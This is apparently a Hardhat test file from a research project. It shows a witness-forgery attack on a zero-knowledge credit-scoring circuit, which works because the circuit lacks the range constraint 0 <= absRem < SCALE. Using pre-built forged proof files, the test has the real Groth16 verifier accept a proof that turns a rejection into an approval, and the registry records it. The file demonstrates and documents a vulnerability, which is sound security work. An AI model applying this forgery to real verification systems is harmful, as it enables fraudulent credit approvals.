import { readFileSync } from 'node:fs';
import { dirname, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

import { expect } from 'chai';
import { network } from 'hardhat';

// ===========================================================================
// Attack C (scenario III): witness forgery within an UNCHANGED circuit (v1).
//
// Attacks A and B (WeightSubstitutionAttack.test.ts) assumed the attacker
// either substitutes the public signal or recompiles the circuit with other
// weights - and thus changes the verification key. This test examines a
// stronger scenario: the constraint system and verification key stay EXACTLY
// the same; only the way the witness is computed changes.
//
// The attack relies on the missing constraint 0 <= absRem < SCALE. The
// equation absProd === absQuot * SCALE + absRem ties two prover-assigned
// values, so it admits the family (absQuot - k, absRem + k * SCALE). The
// shift k changes the model score by a multiple of SCALE and can flip the
// decision.
//
// The input vector is the same as in attacks A and B: the honest model gives
// score -544 and a rejection (y = 0). The proof with the forged witness
// declares y = 1.
// ===========================================================================

const ARTIFACTS = resolve(
	dirname(fileURLToPath(import.meta.url)),
	'../../zero-knowledge/attack',
);

interface SnarkProof {
	pi_a: [string, string, string];
	pi_b: [[string, string], [string, string], [string, string]];
	pi_c: [string, string, string];
}

function load<T>(fileName: string): T {
	return JSON.parse(readFileSync(resolve(ARTIFACTS, fileName), 'utf8')) as T;
}

function toSolidityArgs(proof: SnarkProof) {
	return {
		a: [BigInt(proof.pi_a[0]), BigInt(proof.pi_a[1])] as [bigint, bigint],
		b: [
			[BigInt(proof.pi_b[0][1]), BigInt(proof.pi_b[0][0])],
			[BigInt(proof.pi_b[1][1]), BigInt(proof.pi_b[1][0])],
		] as [[bigint, bigint], [bigint, bigint]],
		c: [BigInt(proof.pi_c[0]), BigInt(proof.pi_c[1])] as [bigint, bigint],
	};
}

async function deployWithRealVerifier() {
	const { viem } = await network.create();
	const [owner, applicant] = await viem.getWalletClients();

	const verifier = await viem.deployContract('Groth16Verifier');
	const registry = await viem.deployContract('CreditRegistry', [
		verifier.address,
	]);

	return { registry, verifier, owner, applicant };
}

describe('Attack C: witness forgery without changing the circuit', function () {
	const honestSignals = load<string[]>('public_honest.json');
	const forgedProof = toSolidityArgs(load<SnarkProof>('forged_proof.json'));
	const forgedSignals = load<string[]>('forged_public.json');

	it('the same application yields opposite decisions', function () {
		expect(honestSignals[0]).to.equal('0');
		expect(forgedSignals[0]).to.equal('1');

		console.log(
			`\n      honest witness -> y = ${honestSignals[0]} (deny, score = -544)`,
		);
		console.log(
			`      forged witness -> y = ${forgedSignals[0]} (approve, score shifted by 999)`,
		);
	});

	it('the real Groth16 verifier accepts the forged proof', async function () {
		const { verifier } = await deployWithRealVerifier();

		const accepted = await verifier.read.verifyProof([
			forgedProof.a,
			forgedProof.b,
			forgedProof.c,
			[BigInt(forgedSignals[0])],
		]);

		console.log(
			`\n      verifyProof(forged proof) = ${accepted}  <-- should be false`,
		);

		expect(
			accepted,
			'the verifier accepted a proof built on a forged witness',
		).to.equal(true);
	});

	it('the registry records a credit approval the model never issued', async function () {
		const { registry, applicant } = await deployWithRealVerifier();

		await registry.write.anchorCreditDecision(
			[
				7n,
				forgedProof.a,
				forgedProof.b,
				forgedProof.c,
				[BigInt(forgedSignals[0])],
			],
			{ account: applicant.account },
		);

		const [isApproved, , exists] = await registry.read.userApplications([
			applicant.account.address,
			7n,
		]);

		console.log(
			`\n      registry record: exists = ${exists}, isApproved = ${isApproved}`,
		);
		console.log(
			'      CONCLUSION: hypothesis H1 is rejected - a decision inconsistent',
		);
		console.log(
			'                  with the published weights can be recorded while',
		);
		console.log('                  the verifier address stays unchanged.');

		expect(exists).to.equal(true);
		expect(
			isApproved,
			'the registry holds an approval the honest model never issued',
		).to.equal(true);
	});
});
